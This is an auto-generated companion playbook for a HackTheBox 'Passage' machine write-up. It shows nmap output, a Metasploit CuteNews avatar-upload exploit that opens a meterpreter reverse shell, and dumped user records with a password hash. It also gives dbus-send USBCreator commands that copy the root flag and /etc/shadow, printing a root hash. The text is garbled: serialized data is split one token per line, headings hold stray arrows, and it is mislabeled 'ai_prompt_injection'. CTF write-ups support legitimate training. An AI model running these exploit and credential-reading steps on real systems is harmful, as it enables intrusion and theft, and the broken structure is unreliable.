# Passage - Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-76FAF37107126901`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Passage/passage-HTB-WU-noraj.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Passage/passage-HTB-WU-noraj.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `ai_prompt_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Passage - Write-up.

## Concept

Reproduce the documented solution for Passage - Write-up and recover the flag.

## Objective

Reproduce the documented solution for Passage - Write-up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Port and service scan with nmap:
- 2021-03-08
- :
- The first clue is that port 631 (Internet Printing Protocol(IPP)) is open on localhost.

## Tools

nmap, file, john

## Phases

### recon: Port and service scan with nmap:

→ ,

```bash
Nmap scan report for {target_ip}
Host is up (0.027s latency).
Not shown: 65533 closed ports
PORT
STATE SERVICE VERSION
22/tcp open ssh
OpenSSH 7.2p2 Ubuntu 4 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|
2048 17:eb:9e:23:ea:23:b6:b1:bc:c6:4f:db:98:d3:d4:a1 (RSA)
|
256 71:64:51:50:c3:7f:18:47:03:98:3e:5e:b8:10:19:fc (ECDSA)
|_ 256 fd:56:2a:f8:d0:60:a7:f1:a0:a1:47:a4:38:d6:a8:a1 (ED25519)
80/tcp open http
Apache httpd 2.4.18 ((Ubuntu))
| http-methods:
|_ Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Passage News
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**Expected:** # Nmap 7.80 scan initiated Mon Sep 7 14:40:30 2020 as: nmap -sSVC -p- -oA nmap_full -v
{target_ip}
...
Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Mon Sep 7 14:40:57 2020 -- 1 IP address (1 host up) scanned in 26.35 seconds

### analysis: 2021-03-08

, →

**Expected:** msf5 exploit(unix/webapp/cutenews_avatar_rce) > set USERNAME noraj
USERNAME => noraj
msf5 exploit(unix/webapp/cutenews_avatar_rce) > set rHOSTS {target_ip}
rHOSTS => {target_ip}
msf5 exploit(unix/webapp/cutenews_avatar_rce) > set LHOST {target_ip}
LHOST => {target_ip}
msf5 exploit(unix/webapp/cutenews_avatar_rce) > run
...
[*] Started reverse TCP handler on {target_ip}:4444
[*] http://{target_ip}:80 - CuteNews is 2.1.2
[+] Authentication was successful with user: noraj
[*] Trying to upload lgepbxvv.php
[+] Upload successfully.
[*] Sending stage (38288 bytes) to {target_ip}
[*] Meterpreter session 1 opened ({target_ip}:4444 -> {target_ip}:57094) at 2020-09-07
15:50:18 +0200
...
meterpreter >

### analysis: :

→ , → , → , , → , → , → , → , → , →

**Expected:** a
:
1
:
{s
:
5
:
"email"
;
a
:
1
:
{s
:
16
:
"paul@passage.htb"
;
s
:
10
:
"paul-coles"
;
}}
a
:
1
:
{s
:
2
:
"id"
;
a
:
1
:
{i
:
1598829833
;
s
:
6
:
"egre55"
;
}}
a
:
1
:
{s
:
5
:
"email"
;
a
:
1
:
{s
:
15
:
"egre55@test.com"
;
s
:
6
:
"egre55"
;
}}
a
:
1
:
{s
:
4
:
"name"
;
a
:
1
:
{s
:
5
:
"admin"
;
a
:
8
:
{s
:
2
:
"id"
;
s
:
10
:
"1592483047"
;
s
:
4
:
"name"
;
s
:
5
:
"admin"
;
s
:
3
:
"acl"
;
s
:
1
:
"1"
;
s
:
5
:
"email"
;
s
:
17
:
"nadav@passage.htb"
;
s
:
4
:
"pass"
;
s
:
64
:
"7144a8b531c27a60b51d81ae16be3a81cef722e11b43a26fde0ca97f9e1485e1"
;
s
:
3
:
"lts"
;
s
:
10
:
"1592487988"
;
s
:
3
:
"ban"
;
s
:
10
:
"1599484332"
;
s
:
3
:
"cnt"
;
s
:
1
:
"2"
;
}}}
a
:
1
:
{s
:
2
:
"id"
;
a
:
1
:
{i
:
1598910896
;
s
:
6
:
"hacker"
;
}}
a
:
1
:
{s
:
5
:
"email"
;
a
:
1
:
{s
:
15
:
"noraj@htb.local"
;
s
:
5
:
"noraj"
;
}}
a
:
1
:
{s
:
2
:
"id"
;
a
:
1
:
{i
:
1592483281
;
s
:
9
:
"sid-meier"
;
}}
a
:
1
:
{s
:
4
:
"name"
;
a
:
1
:
{s
:
5
:
"noraj"
;
a
:
11
:
{s
:
2
:
"id"
;
s
:
10
:
"159
...
a
:
1
:
{s
:
5
:
"email"
;
a
:
1
:
{s
:
17
:
"nadav@passage.htb"
;
s
:
5
:
"admin"
;
}}
a
:
1
:
{s
:
5
:
"email"
;
a
:
1
:
{s
:
15
:
"kim@example.com"
;
s
:
9
:
"kim-swift"
;
}}
a
:
1
:
{s
:
5
:

### analysis: The first clue is that port 631 (Internet Printing Protocol(IPP)) is open on localhost.

, → , → , → , → , → , → , → , → → , → , → , → ,

**Expected:** $ ss -nlpt
State
Recv-Q Send-Q
Local Address:Port
...
Peer Address:Port
...
LISTEN
0
128
*:22
...
*:*
...
LISTEN
0
5
127.0.0.1:631
...
*:*
...
LISTEN
0
128
:::80
...
:::*
...
LISTEN
0
128
:::22
...
:::*
...
LISTEN
0
5
::1:631
...
:::*

### analysis: .

→ , → ,

**Expected:** $ dbus-send --system --print-reply --dest=com.ubuntu.USBCreator /com/ubuntu/USBCreator
com.ubuntu.USBCreator.Image string:/root/root.txt string:/tmp/flag boolean:true
...
method return time=1599506246.809850 sender=:1.330 -> destination=:1.349 serial=25
reply_serial=2
...
nadav@passage:/tmp$ cat flag
47a715c664ab8efbf982251c79968757

### analysis: 3.9 Bonus

, →

**Expected:** $ dbus-send --system --print-reply --dest=com.ubuntu.USBCreator /com/ubuntu/USBCreator
com.ubuntu.USBCreator.Image string:/etc/shadow string:/tmp/shadow boolean:true
...
$ cat /tmp/shadow | grep root
root:$6$mjc8Tvgr$L56bn5KQDtOyKRdXBTL4xcmT7FVWJbds.Fo0FVc11PWliaNu5ASAxKzaEddyaYGMxGQPUNo5UpxT/nawzS8TW0:18464:0:99999:7:::

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Passage/passage-HTB-WU-noraj.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Passage/passage-HTB-WU-noraj.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
